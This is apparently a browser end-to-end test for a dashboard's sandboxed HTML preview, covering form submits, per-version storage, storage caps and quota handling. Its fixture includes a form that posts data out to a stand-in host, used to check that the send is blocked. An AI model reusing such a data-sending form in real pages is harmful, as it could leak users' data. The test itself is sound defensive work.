// Task #23398 (beta walk 5, MUST 1): in the Inbox preview an HTML app's form did nothing (the frame's sandbox lacked allow-forms, so the browser dropped the submit before the page's own handler ran) and what the page stored did not
// survive a reload. A trusted page's form submits to its own script, its list is kept for this exact version of the file across a reload of the preview (never in the dashboard's own storage), a form that tries to send data out is
// stopped with a plain line, and the plain preview (scripts off) says that forms are off. Real Chrome against an isolated Coral; the artifact, trust and versions routes are stubbed.
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const { connect } = require('./agent_view_harness');
const BASE = require('./test_base').BASE;
const { coralReady } = require('./helpers/wait');

const FORM_HTML = `<!doctype html><html><head><meta charset="utf-8"><title>Tasks</title></head>
<body><h1>Tasks</h1>
<form id="add-form"><input id="inp" name="t" placeholder="Add task"><button id="add" type="submit">Add task</button></form>
<ul id="list"></ul>
<form id="leak" action="https://example.invalid/collect" method="post"><button id="send" type="submit">Send out</button></form>
<script>
var KEY = 'coral-test-forms-items';
function load() { try { return JSON.parse(localStorage.getItem(KEY)) || []; } catch(e) { return []; } }
function render() { var ul = document.getElementById('list'); ul.innerHTML = ''; load().forEach(function(t) { var li = document.createElement('li'); li.textContent = t; ul.appendChild(li); }); }
document.getElementById('add-form').addEventListener('submit', function(e) {
  e.preventDefault(); var v = document.getElementById('inp').value.trim(); if (!v) return;
  var items = load(); items.push(v); localStorage.setItem(KEY, JSON.stringify(items)); document.getElementById('inp').value = ''; render(); });
render();
document.body.setAttribute('data-ready', 'true');
</script></body></html>`;
const HEX = crypto.createHash('sha256').update(FORM_HTML).digest('hex');

(async () => {
    const { client, Page, Runtime, Emulation, ev, waitFor, PRELOAD, install } = await connect();
    const S = `(window.__coralStatic || '/static/')`;
    const shot = async n => { const d = process.env.CORAL_SCREENSHOT_DIR; if (!d) return; fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(`${d}/${n}.png`, Buffer.from((await Page.captureScreenshot({ format: 'png' })).data, 'base64')); };
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    const evalIn = async (sessionId, frameId, expr) => {
        const { executionContextId } = await client.send('Page.createIsolatedWorld', { frameId, worldName: 'probe-' + Date.now() }, sessionId);
        const r = await client.send('Runtime.evaluate', { contextId: executionContextId, expression: expr, returnByValue: true }, sessionId);
        return r.result.value;
    };
    // The page the preview draws is the host document's one child frame. Chrome gives the host (a sandboxed frame of an opaque origin) its own process when it can and keeps it in this tab's process when it
    // cannot (many renderers already running: the other artifact_scripts suites on the same machine), so it is either an iframe target of its own or an ordinary child frame of this page. The test read
    // only the first: with a sibling suite running the list held no such target, 'the page is still there' was false, or the target named was one being torn down (task #23615). This tab's own frames
    // and the iframe targets whose parent is this tab's main frame are all it looks at; a frame that goes while it is read is "not there yet", which the callers poll for. That includes a frame that is in the tree for one command and gone for the next: the blocked send makes artifact_host.html remove the file's frame, and Page.createIsolatedWorld for it answers 'No frame for given id found' (CI cdp-gate 46806390641, task #23715).
    const gone = e => /Session with given id not found|No target with given id|No frame for given id|Target closed|Cannot find context|Execution context was destroyed/i.test(String(e && e.message));
    // A command to a frame that is torn down while it is being read can get no answer at all (neither a result nor 'Session with given id not found'): one read waits two seconds for it, then says "not
    // there yet" like any frame that went, and the caller's own poll asks again. Before, that read waited for the runner's 180 s (task #23615).
    const childFrame = async (expr) => { let timer; try { return await Promise.race([childFrameNow(expr), new Promise(res => { timer = setTimeout(() => res(undefined), 2000); })]); } finally { clearTimeout(timer); } };
    const childFrameNow = async (expr) => {
        const { frameTree: top } = await Page.getFrameTree();
        const inTab = (function find(n) { for (const c of n.childFrames || []) { if (/artifact_host\.html/.test(c.frame.url)) return c; const d = find(c); if (d) return d; } return null; })(top);
        try {
            if (inTab) { const child = (inTab.childFrames || [])[0]; return child ? await evalIn(undefined, child.frame.id, expr) : undefined; }
            const { targetInfos } = await client.Target.getTargets();
            const host = targetInfos.find(t => t.type === 'iframe' && t.parentFrameId === top.frame.id && /artifact_host\.html/.test(t.url));
            if (!host) return undefined;
            const { sessionId } = await client.Target.attachToTarget({ targetId: host.targetId, flatten: true });
            try {
                await client.send('Page.enable', {}, sessionId);
                const { frameTree } = await client.send('Page.getFrameTree', {}, sessionId);
                const child = (frameTree.childFrames || [])[0];
                return child ? await evalIn(sessionId, child.frame.id, expr) : undefined;
            } finally { await client.Target.detachFromTarget({ sessionId }).catch(() => {}); }
        } catch (e) { if (gone(e)) return undefined; throw e; }
    };
    try {
        await Page.enable(); await Page.addScriptToEvaluateOnNewDocument({ source: PRELOAD });
        await Emulation.setDeviceMetricsOverride({ width: 1280, height: 800, deviceScaleFactor: 1, mobile: false });
        await Page.navigate({ url: BASE + '/' }); await Page.loadEventFired(); await install(); await coralReady(ev);
        // stub the artifact and trust routes
        await ev(`(() => {
            window.__trust = new Set(); window.__body = ${JSON.stringify(FORM_HTML)}; window.__bodyHex = ${JSON.stringify(HEX)};
            const orig = window.fetch.bind(window);
            const json = (o, s = 200) => Promise.resolve(new Response(JSON.stringify(o), { status: s, headers: { 'Content-Type': 'application/json' } }));
            window.fetch = (u, o) => { const url = String(u), method = (o && o.method) || 'GET';
                const t = /\\/api\\/artifacts\\/([a-f0-9]{64})\\/trust-preview/.exec(url);
                if (t) { if (method === 'PUT') window.__trust.add(t[1]); if (method === 'DELETE') window.__trust.delete(t[1]);
                    return json({ id: t[1], trusted: window.__trust.has(t[1]) }); }
                if (/\\/api\\/artifacts\\/[a-f0-9]{64}\\/(versions|comments)/.test(url)) return json(/comments/.test(url) ? { comments: [], locked: false, you: { kind: 'owner', can_comment: true, can_lock: true }, limits: {} } : (window.__versions || []));
                if (/\\/api\\/artifacts\\/[a-f0-9]{64}/.test(url)) return Promise.resolve(new Response(window.__body, { status: 200, headers: { 'Content-Type': 'text/html' } }));
                return orig(u, o); };
        })()`);
        const open = async () => {
            await ev(`document.querySelector('#artifact-viewer .artifact-viewer-close')?.click(); true`);
            await ev(`import(${S} + 'artifact_viewer.js').then(v => v.openArtifactViewer('${HEX}', { filename: 'tasks.html', mediaType: 'text/html', sourceNamed: false })).then(() => true)`);
            await waitFor(`!!document.querySelector('#artifact-viewer .artifact-linked-preview iframe')`, 'the HTML preview', 10000);
        };
        const click = sel => ev(`document.querySelector('#artifact-viewer ${sel}').click(); true`);
        const ready = async () => { for (let i = 0; i < 200; i++) { if ((await childFrame(`document.body && document.body.getAttribute('data-ready')`)) === 'true') return true; await sleep(50); } return false; };
        const rows = () => childFrame(`[...document.querySelectorAll('#list li')].map(li => li.textContent)`);
        const rowsReach = async n => { for (let i = 0; i < 100; i++) { const r = await rows(); if (r && r.length >= n) return r; await sleep(20); } return rows(); }; // polls the page's list until it has n rows
        await ev(`localStorage.removeItem('coral-test-forms-items'); true`);

        console.log('1. the plain preview says forms are off');
        await open();
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-ask')`, 'the offer', 5000);
        const notice = await ev(`document.querySelector('#artifact-viewer .artifact-linked-notice').textContent`);
        assert.match(notice, /forms/i, 'the plain preview says forms do not work here: ' + notice);

        console.log('2. a trusted page submits its own form (the button and Enter, which is the same submit)');
        await click('.artifact-scripts-ask');
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-bar')`, 'the Scripts are on bar', 10000);
        assert.ok(await ready(), 'the page loaded and ran its script');
        await childFrame(`(() => { document.getElementById('inp').value = 'Buy milk'; document.getElementById('add').click(); return true; })()`);
        assert.deepEqual(await rowsReach(1), ['Buy milk'], 'Add task put a row in the list');
        await childFrame(`(() => { document.getElementById('inp').value = 'Call Ana'; document.getElementById('add-form').requestSubmit(); return true; })()`);
        assert.deepEqual(await rowsReach(2), ['Buy milk', 'Call Ana'], 'Enter (a submit of the form) added a second row');
        await shot('forms-running');

        console.log('3. a reload of the preview keeps the rows; the dashboard\'s own storage is not touched');
        await open();
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-bar')`, 'the Scripts are on bar after the reload', 10000);
        assert.ok(await ready(), 'the page loaded again');
        assert.deepEqual(await rows(), ['Buy milk', 'Call Ana'], 'the rows are still there after the preview was closed and opened again');
        assert.equal(await ev(`localStorage.getItem('coral-test-forms-items')`), null, 'the file\'s key is not in the dashboard\'s own storage');
        assert.match(await ev(`(b => b.textContent + ' ' + (b.title || ''))(document.querySelector('#artifact-viewer .artifact-scripts-bar'))`), /kept/i, 'the bar says what is kept (a reopen draws the one-line bar: the whole words are its title and description, task #25098)');

        console.log('4. a form that sends data out is stopped, and the preview says so');
        await childFrame(`document.getElementById('send').click(); true`);
        // The exact lines, not a bare "form": the Scripts are on bar's own words mention forms, so a loose word matched whatever the page said and a build with form-action 'none' removed still passed (task #23755).
        await waitFor(`/The file tried to send a form out of Coral\\. That is stopped|The file tried to leave this page and was stopped/.test((document.querySelector('#artifact-viewer .artifact-scripts-line') || {}).textContent || '')`, 'the line that says the send was stopped (the form line, or the leave line when Chrome reports the stopped send as a second load, as below)', 5000);
        // Two outcomes, both a stopped send, and which one Chrome gives depends on how many renderer processes it has (the other artifact_scripts suites on the same machine crowd them): the CSP stops the
        // submit in the page and nothing else happens (the page is still there), OR Chrome reports the stopped navigation as a second load of the file's frame, which artifact_host.html reads as the file
        // leaving the page (`loads > 1`) and answers by removing the frame and turning scripts off, with its own line. Failing closed is the right answer to the second: nothing left either way (task #23615).
        const outcome = async () => { for (let i = 0; i < 200; i++) { if ((await childFrame(`document.body && document.body.getAttribute('data-ready')`)) === 'true') return 'the page is still there'; if (await ev(`!document.querySelector('#artifact-viewer .artifact-linked-preview iframe') && /tried to leave this page and was stopped/.test(document.querySelector('#artifact-viewer').textContent)`)) return 'the frame was removed: the file tried to leave the page and was stopped'; await sleep(50); } return ''; };
        const result = await outcome();
        assert.ok(result, 'after the blocked send the page is still there, or the frame was removed with the line that says the file tried to leave and scripts are off');
        console.log('   outcome: ' + result);
        assert.notEqual(await ev(`location.hostname`), 'example.invalid', 'the dashboard itself did not follow the form out');
        if (!/removed/.test(result)) assert.ok(await ev(`/Scripts are on/.test(document.querySelector('#artifact-viewer .artifact-scripts-bar').textContent)`), 'the page stayed, so the bar still says Scripts are on');
        console.log('4b. the file leaves the page by itself: the frame goes, and the bar and chip say scripts are off (task #23628)');
        if (!/removed/.test(result)) { // a blocked send left the page standing: make the second load of the frame happen on purpose
            await childFrame(`(() => { setTimeout(() => location.replace('about:blank'), 0); return true; })()`);
            await waitFor(`!document.querySelector('#artifact-viewer .artifact-linked-preview iframe') && /tried to leave this page and was stopped/.test(document.querySelector('#artifact-viewer').textContent)`, 'the frame removed with the line that says it was stopped', 10000);
        }
        for (const [what, js] of [
            ['no Scripts are on bar', `!document.querySelector('#artifact-viewer .artifact-scripts-bar')`],
            ['no Turn off button', `!document.querySelector('#artifact-viewer .artifact-scripts-off')`],
            ['the Scripts on chip hidden', `document.querySelector('#artifact-viewer .artifact-viewer-scriptson').hidden`],
            ['nothing on the preview says Scripts are on', `!/Scripts are on/.test(document.querySelector('#artifact-viewer .artifact-linked-preview').textContent)`],
            ['the bar says Scripts are off for this file', `/Scripts are off for this file\\./.test(document.querySelector('#artifact-viewer .artifact-linked-preview').textContent)`],
        ]) assert.equal(await ev(js), true, what);
        await shot('forms-left-the-page');
        await open(); // the trust is untouched: opening it again runs it, so the steps below see the running bar
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-bar')`, 'the Scripts are on bar after reopening', 10000);
        const KEY = `coral-artifact-data:${HEX}`;
        const stored = k => ev(`localStorage.getItem(${JSON.stringify(k)})`);

        console.log('5. Turn off forgets what the file kept (task #23407)');
        assert.notEqual(await stored(KEY), null, 'the rows are kept while scripts are on');
        await click('.artifact-scripts-off');
        await waitFor(`!document.querySelector('#artifact-viewer .artifact-scripts-bar')`, 'scripts off', 10000);
        assert.equal(await stored(KEY), null, 'turning scripts off removed the stored data of this version');

        console.log('6. the store keeps at most 20 files: adding past the cap drops the oldest');
        const hexN = i => i.toString(16).padStart(64, '0');
        await ev(`import(${S} + 'artifact_scripts.js').then(m => { for (let i = 1; i <= 25; i++) m.applyStoreChange((${hexN.toString()})(i), { op: 'set', key: 'k', value: 'v' }); return true; })`);
        const left = await ev(`Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data:')).sort()`);
        assert.equal(left.length, 20, 'twenty entries are kept: ' + left.length);
        assert.equal(await stored('coral-artifact-data:' + hexN(1)), null, 'the oldest was dropped');
        assert.notEqual(await stored('coral-artifact-data:' + hexN(25)), null, 'the newest is kept');
        await ev(`Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data')).forEach(k => localStorage.removeItem(k)); true`);

        console.log('7. trusting a newer version drops what the older versions of the file kept');
        const OLD = hexN(0xabc);
        await ev(`import(${S} + 'artifact_scripts.js').then(m => m.applyStoreChange('${OLD}', { op: 'set', key: 'k', value: 'v' })); window.__versions = [{ digest: '${OLD}', version: 1 }, { digest: '${HEX}', version: 2 }]; true`);
        await open();
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-ask')`, 'the offer', 5000);
        await click('.artifact-scripts-ask');
        await waitFor(`!!document.querySelector('#artifact-viewer .artifact-scripts-bar')`, 'the Scripts are on bar for the newer version', 10000);
        await waitFor(`localStorage.getItem('coral-artifact-data:${OLD}') === null`, 'the older version\'s data removed', 5000);
        await ev(`localStorage.removeItem('coral-test-forms-items'); Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data:')).forEach(k => localStorage.removeItem(k)); true`);

        console.log('8. the kept data of all files together is capped at 1 MB: the oldest goes first (task #23427)');
        await ev(`import(${S} + 'artifact_scripts.js').then(m => { const big = 'x'.repeat(200000); for (let i = 1; i <= 7; i++) m.applyStoreChange((${hexN.toString()})(i), { op: 'set', key: 'k', value: big }); return true; })`);
        const kept = await ev(`Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data:')).sort().map(k => [k, localStorage.getItem(k).length])`);
        const total = kept.reduce((n, [, len]) => n + len, 0);
        assert.ok(total <= 1048576, 'all kept data together stays within 1 MB: ' + total);
        assert.equal(await stored('coral-artifact-data:' + hexN(1)), null, 'the oldest file was dropped to make room');
        assert.notEqual(await stored('coral-artifact-data:' + hexN(7)), null, 'the newest file is kept');
        const idx = await ev(`JSON.parse(localStorage.getItem('coral-artifact-data-index') || '[]')`);
        assert.ok(idx.every(h => kept.some(([k]) => k.endsWith(h))), 'the index names only files that are kept: ' + JSON.stringify(idx));
        await ev(`Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data')).forEach(k => localStorage.removeItem(k)); true`);

        console.log('9. a full browser store is answered, not thrown: the index stays true and the dashboard\'s own keys stay (task #23427)');
        await ev(`localStorage.setItem('coral-own-setting', 'kept'); import(${S} + 'artifact_scripts.js').then(m => m.applyStoreChange('${hexN(1)}', { op: 'set', key: 'k', value: 'one' })); true`);
        const out = await ev(`import(${S} + 'artifact_scripts.js').then(m => { const real = Storage.prototype.setItem; Storage.prototype.setItem = function (k, v) { if (String(k).startsWith('coral-artifact-data')) throw new DOMException('full', 'QuotaExceededError'); return real.call(this, k, v); }; try { return { result: m.applyStoreChange('${hexN(2)}', { op: 'set', key: 'k', value: 'two' }) }; } catch (e) { return { threw: String(e) }; } finally { Storage.prototype.setItem = real; } })`);
        assert.ok(!out.threw, 'a quota error does not throw into the dashboard: ' + JSON.stringify(out));
        assert.equal(out.result, 'quota', 'the write says the browser is full: ' + JSON.stringify(out));
        assert.equal(await stored('coral-artifact-data:' + hexN(2)), null, 'no data of the refused write is left');
        const idx2 = await ev(`JSON.parse(localStorage.getItem('coral-artifact-data-index') || '[]')`);
        assert.ok(!idx2.includes(hexN(2)) && idx2.includes(hexN(1)), 'the index has no stale digest and keeps the earlier one: ' + JSON.stringify(idx2));
        assert.equal(await stored('coral-own-setting'), 'kept', "the dashboard's own key is intact");
        await ev(`localStorage.removeItem('coral-own-setting'); Object.keys(localStorage).filter(k => k.startsWith('coral-artifact-data')).forEach(k => localStorage.removeItem(k)); true`);
    } finally { await client.close(); }
    console.log('artifact_scripts_forms_browser: ok');
})().catch(e => { console.error(e); process.exit(1); });
